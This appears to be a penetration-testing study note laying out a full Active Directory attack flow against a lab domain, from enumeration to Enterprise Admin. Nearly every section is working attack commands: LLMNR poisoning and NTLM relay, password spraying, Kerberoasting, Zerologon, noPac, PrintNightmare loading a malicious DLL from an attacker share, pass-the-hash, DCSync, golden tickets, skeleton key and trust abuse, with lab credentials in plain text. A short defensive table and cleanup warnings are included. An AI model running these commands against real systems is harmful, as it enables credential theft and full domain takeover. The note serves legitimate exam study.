# 🏰 ACTIVE DIRECTORY — ATTACK FLOW
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR] Goal
> **Any domain user → Domain Admin → Enterprise Admin.** Map with BloodHound, harvest creds, walk the shortest path, dominate, then clean up so you don't break the DC.
>
> 🗂️ Section cockpit → [[🗂️ AD_HUB]]  ·  ⚡ Vars first → [[⚡ 0_AD_QUICKSTART]]  ·  📜 Checklist → [[📜 AD-Checklist]]

> [!CAUTION] The two rules that save your run
> 1. 🩸 **BloodHound BEFORE attacks.** Blind swings waste time, trip alerts, and lock accounts. → [[🩸 12_BloodHound]]
> 2. 🔒 **Check lockout policy BEFORE spraying.** `net accounts /domain`. Threshold 3 + 5 sprays = whole domain locked = failed objective.

---

## 🚀 FIRST MOVES (fresh domain foothold)

> [!example] In order, every time
> 1. 🔧 Set target / DC / domain / creds → [[⚡ 0_AD_QUICKSTART]]
> 2. ✅ Validate: `nxc smb DC -u user -p pass` → watch for `[+]` / `(Pwn3d!)`
> 3. 🩸 Collect BloodHound **now** (Phase 1) → mark owned → "Shortest Path to Domain Admins"
> 4. 🍖 Bank the freebies: Kerberoast + AS-REP (Phase 2) — seconds of work
> 5. 🗺️ Let the graph pick your Phase 4 edge; walk it.

---

## 🧭 WHERE AM I? → JUMP

> [!question]- Domain situation → destination (expand)
>
> | Situation | Go to |
> | :--- | :--- |
> | No creds at all | LLMNR poison (Phase 2) · spray guessables |
> | Username list, no password | AS-REP roast + spray (Phase 2) |
> | Any valid creds | BloodHound + Kerberoast (Phase 1–2) |
> | BloodHound shows an ACL edge | Phase 4 → [[📜 13_ACL_Abuse]] |
> | Delegation flagged | Phase 4 → [[🤝 14_Delegation]] |
> | ADCS / CA present | Phase 2 → [[📜 15_ADCS]] |
> | I have replication rights | Phase 4 → DCSync → [[🏰 12_NTDS]] |
> | I'm DA, need the forest | Phase 5 → [[🌲 _Xross_Forest_Abuse]] |
> | I'm DA, need to persist | Phase 4/6 → [[🪙 Golden-Ticket]] · [[🔏 Persistence]] |

---

## 🔍 Phase 1: Enumeration & Mapping

### Initial Domain Enumeration
```powershell
# Native Windows Commands (requires domain user context)
net user /domain                    # List domain users
net group /domain                   # List domain groups
net group "Domain Admins" /domain   # List domain admins
net accounts /domain                # Password & Lockout policy (CRITICAL before spraying)
systeminfo | findstr /i "domain"

# PowerView (Most powerful AD enum tool)
# Import: Import-Module .\PowerView.ps1  OR  . .\PowerView.ps1
Get-Domain                          # Domain info
Get-DomainController                # List DCs
Get-DomainUser                      # All users
Get-DomainUser -SPN                 # Kerberoastable users (have SPNs)
Get-DomainUser -PreauthNotRequired  # AS-REP Roastable users
Get-DomainGroup -Identity "Domain Admins" | Select-Object member
Get-DomainComputer                  # All computers
Get-DomainGPO                       # Group Policy Objects
Get-DomainTrust                     # Domain trusts
Find-LocalAdminAccess               # Where am I local admin? (noisy)
Invoke-ShareFinder                  # Find accessible shares
Find-InterestingDomainAcl -ResolveGUIDs  # Find misconfigured ACLs
```

### BloodHound Data Collection
```powershell
# SharpHound (Windows)
.\SharpHound.exe -c All --outputdirectory C:\Temp\
.\SharpHound.exe -c All,GPOLocalGroup --outputdirectory C:\Temp\   # Include GPO data
.\SharpHound.exe -c All --stealth --outputdirectory C:\Temp\       # Quieter collection
Invoke-BloodHound -CollectionMethod All -OutputDirectory C:\Temp\
```
```bash
# BloodHound-Python (Linux - requires creds)
bloodhound-python -u forend -p Klmcargo2 -d inlanefreight.local -ns 172.16.5.5 -c all --zip

# NetExec BloodHound collection
netexec ldap 172.16.5.5 -u forend -p Klmcargo2 --bloodhound -ns 172.16.5.5 -c all

# Key BloodHound Queries to Run:
# "Find Shortest Paths to Domain Admins"
# "Find AS-REP Roastable Users" / "Find Kerberoastable Users"
# "Find Principals with DCSync Rights"
# "Shortest Paths to Unconstrained Delegation Systems"
```

### LDAP Enumeration (from Linux)
```bash
# ldapsearch (Hunt for passwords in descriptions!)
ldapsearch -x -H ldap://172.16.5.5 -D "forend@inlanefreight.local" -w "Klmcargo2" -b "DC=inlanefreight.local,DC=<tld>" "(objectClass=user)" sAMAccountName description

# windapsearch (Python wrapper)
python3 windapsearch.py --dc-ip 172.16.5.5 -d inlanefreight.local -u forend -p Klmcargo2 --users
python3 windapsearch.py --dc-ip 172.16.5.5 -d inlanefreight.local -u forend -p Klmcargo2 --da
```

> [!tip] 🩸 First thing to grep: user **descriptions**. Admins stash plaintext passwords there constantly. Second: `Find-InterestingDomainAcl`. Deep dives → [[👥 02_User_Enumeration]] · [[📖 07_LDAP]] · [[🩸 12_BloodHound]]

---

## 💥 Phase 2: Credential Harvesting & Initial Attacks

### LLMNR/NBT-NS Poisoning & NTLM Relay
```bash
# Responder (Capture NTLMv2 hashes)
sudo responder -I eth0 -dwFv
hashcat -m 5600 hashes.txt /usr/share/wordlists/rockyou.txt --force

# NTLM Relay Attack (Requires: SMB signing disabled on target)
# 1. Generate target list
netexec smb 192.168.1.0/24 --gen-relay-list relay_targets.txt
# 2. Edit /etc/responder/Responder.conf: SMB = Off, HTTP = Off
sudo responder -I eth0 -dwFv --disable-ess
# 3. Relay
ntlmrelayx.py -tf relay_targets.txt -smb2support -c "whoami"       # RCE
ntlmrelayx.py -tf relay_targets.txt -smb2support                   # Dump SAM
ntlmrelayx.py -t ldaps://172.16.5.5 --escalate-user forend            # LDAP Escalation

# mitm6 + ntlmrelayx (IPv6 DNS poisoning → WPAD → relay)
sudo mitm6 -d inlanefreight.local
ntlmrelayx.py -6 -t ldaps://172.16.5.5 -wh attacker-wpad.inlanefreight.local --delegate-access
```
→ Deep dive: [[🕸️ 16_LLMNR_NBTNS]]

### Spraying, AS-REP Roasting & Kerberoasting
```bash
# Password Spraying (Check lockout policy first!)
netexec smb 172.16.5.5 -u users.txt -p 'Summer2024!' --continue-on-success
kerbrute passwordspray --dc 172.16.5.5 -d inlanefreight.local users.txt 'Password123' # Stealthier

# AS-REP Roasting (Users without Kerberos pre-auth)
GetNPUsers.py inlanefreight.local/ -usersfile users.txt -dc-ip 172.16.5.5 -outputfile asrep_hashes.txt -no-pass
hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt --force

# Kerberoasting (Request TGS for accounts with SPNs)
GetUserSPNs.py inlanefreight.local/forend:Klmcargo2 -dc-ip 172.16.5.5 -outputfile kerberoast_hashes.txt
hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt --force
```
```powershell
# PowerView Equivalents
Get-DomainUser -PreauthNotRequired | select samaccountname
Get-DomainUser -SPN | select samaccountname, serviceprincipalname
Invoke-Kerberoast -OutputFormat Hashcat | Select-Object -ExpandProperty hash
```
→ Deep dives: [[🍖 10_ASREP_Roasting]] · [[🍖 11_Kerberoasting]] · [[💦 09_Password_Spraying]]

### Modern AD Exploits & Coercion
```bash
# Coercion Attacks (Force DC to authenticate to attacker)
python3 PetitPotam.py 172.16.5.200 172.16.5.5                    # MS-EFSRPC
python3 printerbug.py inlanefreight.local/forend:Klmcargo2@172.16.5.5 172.16.5.200
coercer coerce -u forend -p Klmcargo2 -d inlanefreight.local -t 172.16.5.5 -l 172.16.5.200

# ADCS (Active Directory Certificate Services) - ESC1 & ESC8
certipy find -u forend@inlanefreight.local -p Klmcargo2 -dc-ip 172.16.5.5 -vulnerable
# ESC1: Request cert with arbitrary UPN
certipy req -u forend@inlanefreight.local -p Klmcargo2 -ca <CA-NAME> -template <VULN-TEMPLATE> -upn administrator@inlanefreight.local
certipy auth -pfx administrator.pfx -dc-ip 172.16.5.5   # Get NTLM hash
# ESC8: Relay to CA Web Enrollment
ntlmrelayx.py -t http://<CA-SERVER>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController

# Zerologon (CVE-2020-1472) - Unauthenticated DC password reset
python3 cve-2020-1472-exploit.py <DC-NETBIOS-NAME> 172.16.5.5
secretsdump.py -no-pass -just-dc inlanefreight.local/<DC-NETBIOS-NAME>$@172.16.5.5

# noPac (CVE-2021-42278 + CVE-2021-42287) - User to DA
python3 noPac.py inlanefreight.local/forend:Klmcargo2 -dc-ip 172.16.5.5 --impersonate administrator -shell

# PrintNightmare (CVE-2021-1675)
python3 CVE-2021-1675.py inlanefreight.local/forend:Klmcargo2@172.16.5.5 '\\172.16.5.200\share\malicious.dll'
```
→ Deep dive: [[📜 15_ADCS]] · [[🎫  Certipy Quick Ref]] · [[🩸 _Bleeding_Edge_Vuln]]

> [!danger] ⚡ Reflex table — these are the shortcuts that win domains
> | You have | Do this |
> | :--- | :--- |
> | A username list | AS-REP roast first (no creds needed) |
> | Any creds | Kerberoast + BloodHound immediately |
> | SMB signing off on hosts | Responder + ntlmrelayx |
> | A vulnerable cert template | `certipy` ESC1/ESC8 |
> | Unpatched DC | noPac / Zerologon (⚠️ cleanup required) |

---

## 🏃 Phase 3: Lateral Movement & Execution

### Hash & Ticket Passes
```bash
# Pass the Hash (PtH)
netexec smb <target-IP> -u forend -H 2b576acbe6bcfda7294d6bd18041b8fe
impacket-wmiexec inlanefreight.local/forend@172.16.5.25 -hashes :2b576acbe6bcfda7294d6bd18041b8fe
evil-winrm -i 172.16.5.25 -u forend -H 2b576acbe6bcfda7294d6bd18041b8fe

# Pass the Ticket (PtT)
# Dump tickets: mimikatz# sekurlsa::tickets /export
export KRB5CCNAME=/path/to/ticket.ccache
secretsdump.py -k -no-pass inlanefreight.local/forend@<DC-hostname>

# Overpass the Hash (Convert NTLM to Kerberos TGT)
# mimikatz# sekurlsa::pth /user:forend /domain:inlanefreight.local /ntlm:2b576acbe6bcfda7294d6bd18041b8fe /run:powershell.exe
```

### Remote Execution Methods
```bash
# Impacket Suite
impacket-psexec inlanefreight.local/forend:Klmcargo2@172.16.5.25      # Noisy, creates service
impacket-wmiexec inlanefreight.local/forend:Klmcargo2@172.16.5.25     # Less noisy
impacket-dcomexec inlanefreight.local/forend:Klmcargo2@172.16.5.25    # Uses DCOM
impacket-smbexec inlanefreight.local/forend:Klmcargo2@172.16.5.25     # File-less

# NetExec (Swiss Army Knife for Lateral Movement)
netexec smb 192.168.1.0/24 -u forend -p Klmcargo2 -x "whoami"
netexec winrm 172.16.5.25 -u forend -p Klmcargo2 -x "whoami"
netexec mssql 172.16.5.25 -u forend -p Klmcargo2 -q "SELECT @@version"
```
→ Deep dives: [[🧂 13_Pass_The_Hash]] · [[🎟️ 14_Pass_The_Ticket]] · [[🍘 CrackMapExec-Flow]] · [[🗂️ LATERAL_HUB]]

> [!tip] 🧂 Spread before you crack. Got one NTLM hash? PtH it across the whole subnet with `nxc smb <range> -u user -H <hash>` before wasting time on hashcat. A `(Pwn3d!)` anywhere = new foothold.

---

## 👑 Phase 4: Domain PrivEsc & Persistence

### ACL Abuse & DCSync
```powershell
# ACL / ACE Abuse (GenericAll, GenericWrite, WriteOwner, WriteDACL, ForceChangePassword)
Find-InterestingDomainAcl -ResolveGUIDs | ?{$_.IdentityReferenceName -match "forend"}

# Abuse GenericAll on user (reset password):
$pass = ConvertTo-SecureString "NewPass123!" -AsPlainText -Force
Set-DomainUserPassword -Identity <target-user> -AccountPassword $pass

# Abuse GenericAll on group (add self to group):
Add-DomainGroupMember -Identity "Domain Admins" -Members forend
```
```bash
# DCSync (Requires DS-Replication-Get-Changes + DS-Replication-Get-Changes-All)
secretsdump.py inlanefreight.local/forend:Klmcargo2@172.16.5.5
# mimikatz# lsadump::dcsync /domain:inlanefreight.local /user:krbtgt
```
→ Deep dives: [[📜 13_ACL_Abuse]] · [[🔄 20_DCSync]] · [[🏰 12_NTDS]]

### Delegation Abuse
```powershell
# Unconstrained Delegation (Machine stores TGTs of connecting users)
Get-DomainComputer -Unconstrained | select name
# Coerce DC to authenticate to this machine (PetitPotam) -> Extract TGT from memory

# Constrained Delegation (Impersonate users to specific services)
Get-DomainComputer -TrustedToAuth | select name, msds-allowedtodelegateto
```
```bash
# Abuse Constrained Delegation (S4U2Self / S4U2Proxy)
getST.py -spn cifs/<target-host> -impersonate Administrator inlanefreight.local/forend:Klmcargo2
export KRB5CCNAME=Administrator.ccache
psexec.py -k -no-pass inlanefreight.local/Administrator@<target-host>
```
→ Deep dive: [[🤝 14_Delegation]]

### Tickets & Persistence
```bash
# Golden Ticket (Requires krbtgt hash, valid for 10 years)
ticketer.py -nthash <krbtgt-hash> -domain-sid S-1-5-21-3842939050-3880317879-2865463114 -domain inlanefreight.local Administrator
export KRB5CCNAME=Administrator.ccache

# Silver Ticket (Requires service account hash, stealthier)
ticketer.py -nthash <service-hash> -domain-sid S-1-5-21-3842939050-3880317879-2865463114 -domain inlanefreight.local -spn <service>/<hostname> Administrator
```
```powershell
# Skeleton Key (Patches LSASS, master password for all users)
# mimikatz# misc::skeleton    # Password becomes: mimikatz

# AdminSDHolder Abuse (Persistent ACL modification)
# Modify AdminSDHolder container permissions → propagates to protected groups (Domain Admins) hourly via SDProp
```
→ Deep dives: [[🪙 Golden-Ticket]] · [[🥈 Silver Ticket]] · [[🔏 Persistence]]

---

## 🌳 Phase 5: Domain Trust Attacks

### Child to Parent Domain (Enterprise Admin)
```bash
# Requires: krbtgt hash of child domain + Child Domain SID + Parent Domain SID
# Create inter-realm golden ticket with Extra-SID (519 = Enterprise Admins)
ticketer.py -nthash <child-krbtgt-hash> \
  -domain-sid <CHILD-SID> \
  -domain <child.domain.com> \
  -extra-sid <PARENT-SID>-519 \
  administrator
export KRB5CCNAME=administrator.ccache
secretsdump.py -k -no-pass <parent.domain.com>/administrator@<PARENT-DC-HOSTNAME>
```

### Cross-Forest Enumeration
```powershell
# If external trust or forest trust exists
Get-DomainUser -Domain <trustedforest.com>
Get-DomainComputer -Domain <trustedforest.com>
```
```bash
netexec smb <TRUSTED-DC-IP> -u forend@inlanefreight.local -p Klmcargo2
```
→ Deep dives: [[📖 _Trust_primer]] · [[🌳 19_Trusts]] · [[🌲 _Xross_Forest_Abuse]]

---

## 🧠 Phase 6: Post-Exploitation & Cleanup

> [!WARNING] Do not break the Domain Controller!
> - **Zerologon:** You MUST restore the DC machine account password using the `secretsdump.py` output and the `reinstall` script, otherwise the DC will lose its secure channel and break replication.
> - **Golden Tickets:** To invalidate a Golden Ticket, the `krbtgt` account password must be reset **twice** (due to AD keeping the previous history).
> - **Skeleton Key:** Rebooting the Domain Controller removes the Skeleton Key from LSASS memory.

---

## 🗺️ Exam Mental Model

```text
Active Directory Attack Flow
 ├── Enum ➔ PowerView / BloodHound / LDAP (Hunt for Descriptions & ACLs)
 ├── Creds ➔ LLMNR/Relay ➔ Spray ➔ AS-REP/Kerberoast ➔ ADCS/Zerologon/noPac
 ├── Lateral ➔ PtH / PtT / Overpass ➔ WMI / WinRM / SMBExec
 ├── PrivEsc ➔ ACL Abuse (GenericAll) ➔ Constrained Delegation ➔ DCSync
 ├── Domain ➔ Golden Ticket (krbtgt) ➔ Child-to-Parent (Extra-SID 519)
 └── Persist ➔ AdminSDHolder ➔ Skeleton Key ➔ Silver Tickets
```

---

## 🛡️ Defensive Perspective

| Attack Vector | Detection (Logs/EDR) | Mitigation |
|---|---|---|
| **LLMNR/NBT-NS Poisoning** | Event ID 4624 (Type 3) from unexpected IPs, Responder artifacts. | Disable LLMNR and NBT-NS via GPO. Enforce SMB Signing globally. |
| **Kerberoasting / AS-REP** | Event ID 4769 (Ticket 0x17) with weak encryption, Event ID 4768 (Pre-auth disabled). | Enforce 25+ character passwords for service accounts. Enable Kerberos pre-auth for all users. |
| **DCSync / Tickets** | Event ID 4662 (Replication rights accessed by non-DC), Event ID 4624 (Logon Type 3 with anomaly). | Restrict "Replicating Directory Changes" to DCs only. Monitor for forged PACs. |
| **Zerologon / noPac** | CVE signatures in EDR, Event ID 4742 (Machine account password reset). | Patch MSFT CVE-2020-1472 and CVE-2021-42287 immediately. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **BloodHound is Mandatory:** Do not guess AD paths. Run SharpHound, import to BloodHound, and run the "Shortest Path to Domain Admins" query.
> 2. **Check the Lockout Policy:** Before running `kerbrute` or `netexec` password sprays, run `net accounts /domain`. If the lockout threshold is 3, and you spray 5 times, you will lock out the entire domain and fail the exam.
> 3. **Descriptions & ACLs:** Always dump LDAP descriptions (`ldapsearch ... description`) and ACLs (`Find-InterestingDomainAcl`). Sysadmins frequently leave plaintext passwords in user descriptions or grant `GenericAll` to low-level helpdesk groups.
> 4. **Zerologon Requires Cleanup:** If you exploit Zerologon, you take over the domain instantly, but if you don't restore the machine account password, you will break the DC and potentially fail the exam objective.

---

## 🔗 Related
🗂️ [[🗂️ AD_HUB]] · [[🔄 Enum_flow]] · [[📜 Windows Privilege Escalation Checklist]] · [[🧂 13_Pass_The_Hash]] · [[🎟️ 14_Pass_The_Ticket]] · [[🔄 00_PIVOT_WORKFLOW]]

---

## 🧪 Practice
- [ ] Capture an NTLMv2 hash using `Responder`, crack it with `hashcat -m 5600`, and use `evil-winrm` to Pass the Hash.
- [ ] Identify a user with `PreauthNotRequired`, perform an AS-REP roast, and crack the hash.
- [ ] Exploit an ADCS ESC1 vulnerability using `certipy` to request a certificate for the Domain Admin, then authenticate to get the NTLM hash.
- [ ] Perform a DCSync attack using `secretsdump.py` to extract the `krbtgt` hash, then forge a Golden Ticket using `ticketer.py`.
- [ ] Abuse a Child-to-Parent domain trust by forging an inter-realm ticket with the Enterprise Admins Extra-SID (519).

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]
